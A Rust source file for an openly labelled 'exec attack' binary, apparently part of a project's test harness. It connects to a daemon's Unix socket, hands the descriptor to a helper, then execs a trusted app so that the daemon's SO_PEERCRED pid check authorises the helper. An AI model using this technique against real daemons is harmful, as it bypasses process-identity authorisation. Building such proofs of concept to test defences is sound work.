//! The exec attack: connect to the API, hand the connection to a helper (`armctl
//! --use-fd`), then exec the real app in this same process, so the pid the daemon
//! got from SO_PEERCRED now runs `armageddon`.
//!
//! attacker --socket PATH --app PATH --helper PATH [--wait-ms N]
use std::os::fd::IntoRawFd;
use std::os::unix::net::UnixStream;
use std::os::unix::process::CommandExt;
use std::process::Command;

use s4_api::arg;

fn main() -> std::io::Result<()> {
    let socket = arg("--socket").ok_or_else(|| std::io::Error::other("--socket"))?;
    let app = arg("--app").ok_or_else(|| std::io::Error::other("--app"))?;
    let helper = arg("--helper").ok_or_else(|| std::io::Error::other("--helper"))?;
    let wait = arg("--wait-ms").unwrap_or_else(|| "50".into());
    let fd = UnixStream::connect(&socket)?.into_raw_fd();
    // Let the helper inherit it: clear close-on-exec.
    // SAFETY: fcntl on a descriptor we own.
    unsafe { libc::fcntl(fd, libc::F_SETFD, 0) };
    Command::new(&helper)
        .args(["--use-fd", &fd.to_string(), "--wait-ms", &wait])
        .spawn()?;
    // Close ours on exec so only the helper holds the connection.
    // SAFETY: as above.
    unsafe { libc::fcntl(fd, libc::F_SETFD, libc::FD_CLOEXEC) };
    Err(Command::new(&app).args(["--idle", "1"]).exec())
}
